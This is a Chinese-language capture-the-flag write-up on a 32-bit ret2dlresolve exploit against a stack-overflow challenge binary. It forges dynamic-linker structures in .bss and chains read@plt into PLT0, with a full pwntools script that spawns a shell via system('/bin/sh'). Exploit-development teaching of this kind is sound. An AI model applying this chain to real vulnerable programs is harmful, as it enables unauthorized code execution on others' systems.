# 32 位 ret2dlresolve 实战 —— ZYPC resolver desk

> 环境：Kali / glibc 2.x / pwntools 4.x
> 目标：不泄露 libc，通过伪造动态链接器所需的表结构，让程序自己解析出 `system` 并调用

---

## 1. 题目信息

```
$ file chall
chall: ELF 32-bit LSB executable, Intel i386, dynamically linked,
       interpreter /lib/ld-linux.so.2, for GNU/Linux 3.2.0, not stripped
```

```
Arch:     i386-32-little
RELRO:    Partial RELRO      ← 必须
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x8048000) ← 必须
```

四个要素齐了：**Partial RELRO + No PIE + 有可写已知地址 + 有 read**，这就是 ret2dlresolve 的标准靶子。

- Partial RELRO → `.got.plt` 可写，且是**延迟绑定**（Full RELRO 会把 PLT 全部提前解析，直接废掉这条路）
- No PIE → `.bss`、`.plt`、各动态表地址全是固定的，可以硬编码

---

## 2. 程序分析

`main`：

```c
int main(void) {
    setvbuf(stdout, NULL, 2, 0);   // 关掉 stdout 缓冲
    puts("ZYPC resolver desk");
    submit();
    return 0;
}
```

`submit`（0x80484ED）：

```asm
submit:
  push  ebp
  mov   ebp, esp
  sub   esp, 68h                 ; buf = [ebp-0x68]
  push  0x11
  push  offset "resolver packet> "
  push  1                        ; write(1, prompt, 0x11)
  call  _write

  push  180h                     ; ★ 读 0x180
  lea   eax, [ebp+buf]
  push  eax
  push  0                        ; read(0, buf, 0x180)
  call  _read

  push  7
  push  offset "queued\n"
  push  1                        ; write(1, "queued\n", 7)
  call  _write

  leave
  retn
```

漏洞：**0x68 字节的缓冲区读了 0x180**。

程序本身没有后门、没有 `system`、没有 `"/bin/sh"`、也没有任何输出地址的地方——完全靠 ret2dlresolve 自己在 `.bss` 里伪造元数据。

---

## 3. 手上有什么

### 3.1 代码与 gadget

| 符号 | 地址 |
|---|---|
| `read@plt` | `0x08048390` |
| `PLT0`（push [GOT+4]; jmp [GOT+8]） | `0x08048370` |
| `pop eax; pop ebx; pop ecx; ret` | `0x080484E6` |
| **`pop ebx; pop ecx; ret`** | **`0x080484E7`** |

gadget 少得可怜，只有 `pop3` 系列。不过 i386 是 cdecl 传参，参数本来就在栈上，够用。

### 3.2 动态节区地址（从 `.dynamic` 里读）

| DT 标签 | 含义 | 地址 |
|---|---|---|
| `DT_STRTAB` | 字符串表 | `0x08048260` |
| `DT_SYMTAB` | 符号表 | `0x080481D0` |
| `DT_JMPREL` | `.rel.plt` | `0x08048324` |
| `DT_VERSYM` | 版本表 | `0x080482D0` |

`.rel.plt` 内容（每项 8 字节）：

```
0x08048324  R_386_JMP_SLOT  __libc_start_main   r_info=0x107
0x0804832C  R_386_JMP_SLOT  read                r_info=0x207
0x08048334  R_386_JMP_SLOT  puts                r_info=0x307
0x0804833C  R_386_JMP_SLOT  write               r_info=0x507
0x08048344  R_386_JMP_SLOT  setvbuf             r_info=0x607
```

### 3.3 可写地址

`_end = 0x0804B060`，但 RW 段的页映射覆盖到 `0x0804C000`，所以 `0x0804BE00` 是合法可写地址。选它作为伪造数据的落点 `D`。

---

## 4. 原理（32 位视角）

### 4.1 延迟绑定干了什么

第一次调用 `puts@plt` 时：

```
puts@plt:
    jmp  *GOT[puts]        ; 还没解析 → 跳回来
    push reloc_arg         ; 压入本重定位项在 .rel.plt 中的位置
    jmp  PLT0
PLT0:
    push [GOT+4]           ; link_map 指针
    jmp  *[GOT+8]          ; _dl_runtime_resolve
```

`_dl_runtime_resolve` 最终调用 `_dl_fixup(link_map, reloc_arg)`：

```c
reloc = DT_JMPREL + reloc_arg;
sym   = DT_SYMTAB + (reloc->r_info >> 8) * sizeof(Elf32_Sym);
name  = DT_STRTAB + sym->st_name;
addr  = lookup(name);          // 去 libc 找到真实地址
*reloc->r_offset = addr;       // 回填 GOT
```

**关键洞察：这三张表的位置全都来自 `.dynamic`，而 `.dynamic` 的位置是固定的（No PIE）。所以只要 `reloc_arg` 能把 `reloc` 指到我们伪造的那 8 个字节上，后面两条链就会顺着我们伪造的 `r_info` / `st_name` 去解引用。**

### 4.2 `reloc_arg` 是字节偏移还是索引？（32/64 位最大的坑）

看 PLT 里 `push` 的立即数：

```
__libc_start_main@plt:  push 0
read@plt:               push 8
puts@plt:               push 0x10
write@plt:              push 0x18
setvbuf@plt:            push 0x20
```

`.rel.plt` 每项 8 字节，`read` 是第 2 项 → 偏移 `8`；`puts` 第 3 项 → `0x10`。

> **i386：`reloc_arg` 是相对 `DT_JMPREL` 的字节偏移，直接 `目标地址 - DT_JMPREL`。**
> **x86_64：`reloc_arg` 是索引，要 `(目标地址 - DT_JMPREL) / 24`。**
>
> 两者机制不同，千万别混。这也是这道题最容易抄错的地方（很多 wp 是 64 位的）。

而且字节偏移免去了对齐约束——i386 下伪造的 `Elf32_Rel` 放在哪都行。

### 4.3 要伪造的三样东西

1. **`Elf32_Rel`**（8 字节）：`r_offset`（回填到哪）、`r_info`（符号索引 + 重定位类型）
2. **`Elf32_Sym`**（16 字节）：`st_name`（符号名在 strtab 中的偏移）、`st_info`、`st_value`、`st_size`、`st_shndx`
3. **符号名字符串** `"system\0"`

---

## 5. 构造

### 5.1 内存布局（`D = 0x0804BE00`）

```
D+0x00  0x0804BE00  "system\0"        ← 符号名
D+0x10  0x0804BE10  Elf32_Sym (16B)   ← 伪造的符号项
D+0x20  0x0804BE20  Elf32_Rel (8B)    ← 伪造的重定位项
D+0x28  0x0804BE28  "/bin/sh\0"       ← system 的参数
```

一共 0x30 字节，一次 `read` 全部写进去。

### 5.2 三个关键数字

```python
st_name   = D - DT_STRTAB            = 0x0804BE00 - 0x08048260 = 0x3BA0
sym_index = (D + 0x10 - DT_SYMTAB)/16 = (0x0804BE10 - 0x080481D0)/16 = 0x3C4
r_info    = (sym_index << 8) | 7     = 0x0003C407        # 7 = R_386_JMP_SLOT
reloc_arg = (D + 0x20) - DT_JMPREL    = 0x0804BE20 - 0x08048324 = 0x3AFC
```

验算：

- `DT_STRTAB + 0x3BA0 = 0x0804BE00` → `"system"` ✓
- `DT_SYMTAB + 0x3C4 * 16 = 0x0804BE10` ✓
- `DT_JMPREL + 0x3AFC = 0x0804BE20` ✓

### 5.3 伪造数据的字节

```
0x0804BE00  73 79 73 74 65 6D 00 00 00 00 00 00 00 00 00 00   "system"
0x0804BE10  A0 3B 00 00 | 00 00 00 00 | 00 00 00 00 | 12 00 00 00
            st_name      st_value      st_size       info/other/shndx
0x0804BE20  00 BE 04 08 | 07 C4 03 00
            r_offset      r_info
0x0804BE28  2F 62 69 6E 2F 73 68 00                           "/bin/sh"
```

`r_offset` 随便给个可写地址即可（glibc 解析完会把 `system` 的地址写到这里），给 `D` 本身就行——写进去的时候名字已经查完了，不影响。

`st_info = 0x12` = `STB_GLOBAL | STT_FUNC`。

---

## 6. ROP 链

### 6.1 链的排布

注意 i386 是 **cdecl：参数在栈上**，所以调 `read` 不需要 `pop edi/pop rsi`，把参数紧跟在返回地址后面即可。
但 `read` 返回后栈上会多出 3 个参数，需要一个 `pop3` 把它们清掉。

```
偏移      内容                        作用
0x6C      read_plt     0x08048390     submit 的返回地址
0x70      pop3         0x080484E7     read 的返回地址
0x74      0                            read 的 fd   = 0
0x78      0x0804BE00                   read 的 buf  = D
0x7C      PLT0         0x08048370     read 的 count ★ 同时是 pop3 的 ret 目标
0x80      0x3AFC                       reloc_arg（PLT0 处的 [esp+4]）
0x84      0xDEADBEEF                   system 的返回地址（无所谓）
0x88      0x0804BE28                   system 的参数 "/bin/sh"
```

### 6.2 一个一石二鸟的小技巧

`0x7C` 这个位置**同时**是：

- `read` 的第 3 个参数 `count`（cdecl：[esp+4]=fd, [esp+8]=buf, [esp+12]=count）
- `pop3` 弹完两个参数后 `ret` 的目标

所以把 `PLT0` 填在这里，`read(0, D, 0x08048370)` —— count 巨大没关系，`read` 只返回实际收到的字节数；返回后 `pop ebx; pop ecx; ret` 正好弹掉 `0` 和 `D`，然后 `ret` 到 `PLT0`，而此刻栈顶恰好是 `reloc_arg`。

### 6.3 完整执行流

```
ret → read@plt
      read(fd=0, buf=0x0804BE00, count=0x08048370)   ← 收下伪造的 0x30 字节
read 返回到 pop3
      pop ebx = 0 ; pop ecx = 0x0804BE00 ; ret → PLT0
PLT0  push link_map ; jmp _dl_runtime_resolve
      _dl_fixup(link_map, reloc_arg=0x3AFC)
      reloc = .rel.plt + 0x3AFC = 0x0804BE20          ← 我们伪造的
      sym   = .dynsym + 0x3C4*16 = 0x0804BE10         ← 我们伪造的
      name  = .dynstr + 0x3BA0   = 0x0804BE00 = "system"
      查到 system 地址，回填 *r_offset，跳过去
system("/bin/sh")                                    ← [esp]=0xDEADBEEF, [esp+4]=0x0804BE28
```

---

## 7. 偏移计算（这题唯一的坑）

```asm
push  ebp
mov   ebp, esp
sub   esp, 68h        ; buf = ebp - 0x68
```

- `buf` 起点 = `ebp - 0x68`
- saved ebp 在 `[ebp]`，返回地址在 `[ebp+4]`
- **`buf → 返回地址` = 0x68 + 4 = `0x6C`**

通用公式：

| 架构 | 指令 | 偏移 |
|---|---|---|
| i386 | `sub esp, N` | `N + 4` |
| x86_64 | `sub rsp, N` | `N + 8` |

写成 `0x68` 会怎样：整条链**前移一个槽位**

```
0x68  read_plt      → 被写进 saved ebp，等于没执行
0x6C  pop3          → 变成真正的返回地址
```

于是 `pop ebx; pop ecx; ret` 弹掉两个 dword 后 `ret` 到 **`0x3AFC`**（正好是你的 `reloc_arg`）—— 跳进未映射地址，SIGSEGV，远程直接 EOF。

**排查口诀：崩在一个"明显不是地址的值"（尤其是自己的 reloc_arg / 参数）上，八成是链错位了一格。**

---

## 8. exp

```python
#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='debug')
elf = ELF('./chall')

# ---------------- 常量（来自 IDA） ----------------
read_plt = 0x08048390      # read@plt
plt0     = 0x08048370      # .plt 头部
pop3     = 0x080484E7      # pop ebx ; pop ecx ; ret   (0x080484E6 是 pop eax)
strtab   = 0x08048260      # DT_STRTAB
symtab   = 0x080481D0      # DT_SYMTAB
jmprel   = 0x08048324      # DT_JMPREL

D        = 0x0804BE00      # 伪造结构写入点

# ---------------- 地址推导 ----------------
sym_addr  = D + 0x10
rel_addr  = D + 0x20
sh_addr   = D + 0x28

sym_index = (sym_addr - symtab) // 16          # 0x3C4
st_name   = D - strtab                         # 0x3BA0
reloc_arg = rel_addr - jmprel                  # 0x3AFC  ← 32 位是字节偏移

log.info('sym_index=%#x st_name=%#x reloc_arg=%#x', sym_index, st_name, reloc_arg)

# ---------------- 伪造数据（0x30 字节） ----------------
fake  = b'system\x00'.ljust(0x10, b'\x00')          # 0x0804BE00
fake += p32(st_name) + p32(0) + p32(0) + p32(0x12)  # 0x0804BE10  Elf32_Sym
fake += p32(D) + p32((sym_index << 8) | 7)          # 0x0804BE20  Elf32_Rel
fake += b'/bin/sh\x00'                              # 0x0804BE28
assert len(fake) == 0x30

# ---------------- ROP 链 ----------------
chain  = p32(read_plt)
chain += p32(pop3)
chain += p32(0)          # read 的 fd
chain += p32(D)          # read 的 buf
chain += p32(plt0)       # read 的 count（兼作 pop3 的 ret 目标）
chain += p32(reloc_arg)  # PLT0 处的 [esp+4]
chain += p32(0xDEADBEEF) # system 的返回地址
chain += p32(sh_addr)    # system 的参数

payload = b'A' * 0x6C + chain          # ★ buf = ebp-0x68，ret 在 +0x6C

# ---------------- 打 ----------------
io = process('./chall')
# io = remote('HOST:PORT', 32782)

io.recvuntil(b'resolver packet> ')
io.send(payload)
sleep(0.3)               # 等主程序那次 read(0x180) 先返回
io.send(fake)
io.interactive()
```

---

## 9. 其他踩过的坑

### 9.1 两次 send 之间必须 sleep

主程序的 `read` 长度是 `0x180`。如果 payload（0x8C）和伪造数据（0x30）**几乎同时到达**，那一次 `read` 会把两者一起吞掉，后面 ROP 里的 `read` 就永远等不到数据 → 卡死。

加 `sleep(0.3)`（远程建议 0.5）。

### 9.2 `st_info` 要写 `0x12`

`0x12 = STB_GLOBAL(1) << 4 | STT_FUNC(2)`。

填 `0` 是 `STB_LOCAL`，属于"碰巧能过"——不保险。老老实实写 `0x12`。

### 9.3 versym 越界读

`.gnu.version` 只有几十项，而伪造符号的索引是 `0x3C4`（964），glibc 会读：

```
vernum[0x3C4] = *(uint16*)(DT_VERSYM + 0x3C4 * 2)
              = *(uint16*)(0x080482D0 + 0x788)
              = *(uint16*)0x08048A58
```

这道题里 `0x08048A58` 落在 `.eh_frame`(结束 0x80486CF) 和 `.init_array`(0x8049F0C) 之间的映射页里，是全 0：

- `ndx = 0` → `l_versions[0]` → `hash == 0` → `version = NULL` → 走**无版本查找** → 能命中 `system`

**如果换一道题、这个位置不是 0**，版本号就对不上，`_dl_lookup_symbol_x` 返回 NULL → `_dl_fixup` 返回 0 → 跳 0 崩。这是 32 位 ret2dlresolve 的隐性坑，调不出来时可以用 gdb `x/2xb 0x8048a58` 看一眼。

### 9.4 静态链接的 binary 想都别想

`file` 一看 `statically linked`，就意味着进程里没有 `.plt`、没有 GOT、没有 `_dl_runtime_resolve`。ret2dlresolve 的**整个前提**不存在。这种题请换 SROP / 纯 ROP / mprotect+shellcode。

### 9.5 远程打不通先查网络

拿到 `EOF` / `Connection refused` 时，先分清：

- **本地 `process` 通、远程不通** → 先怀疑网络/端口（尤其 `32768–60999` 这种 Docker 临时端口，容器一重启就换端口）
- **本地也不通** → 代码问题

---

## 10. 一句话总结

> ret2dlresolve = **不泄露 libc 也能调用任意 libc 函数**。
> 因为 `.dynamic`、`.dynsym`、`.dynstr`、`.rel.plt` 的位置都是固定的（No PIE），
> 所以只要把 `reloc_arg` 指到一块自己写的 `Elf32_Rel` 上，
> `_dl_fixup` 就会顺着伪造的 `r_info → Elf32_Sym → st_name` 一路解引用到 `"system"`，
> 查完地址后替我们把函数调起来。

前提四条：**Partial RELRO / No PIE / 已知可写地址 / 能写任意数据（read）**。

---

## 11. 面试可能被追问

**Q：为什么必须 Partial RELRO？**
Full RELRO 会用 `-z now` 在程序启动时把所有 PLT 全部解析完，`.rel.plt` 不再参与运行期工作，`PLT0` 也不会再被触发，这条路直接没了。

**Q：为什么必须 No PIE？**
`.dynamic` 里的 `DT_JMPREL / DT_SYMTAB / DT_STRTAB` 是绝对地址，我们算 `st_name`、`sym_index`、`reloc_arg` 全靠它。开了 PIE 就得先泄露基址，那就得换个思路（有泄露的情况下一般也不再用 ret2dlresolve）。

**Q：为什么不直接 `system@plt`？**
程序里根本没导入 `system`——`.rel.plt` 只有 5 项，没有 `system`，也就没有 `system@plt` 和它的 GOT 项。ret2dlresolve 正是用来"创造一个不存在的 PLT 项"。

**Q：和 `ret2libc` 比有什么优势？**
不需要 libc 版本、不需要泄露地址。缺点是依赖 Partial RELRO + No PIE，条件更苛刻。

**Q：32 位和 64 位写法差在哪？**
`reloc_arg` 语义：i386 是**字节偏移**，x86_64 是 `(差值 / 24)` 的**索引**。另外 64 位还要考虑 `Elf64_Rela` 多了 `r_addend`、以及 `pop rdi/rsi/rdx` 的获取。
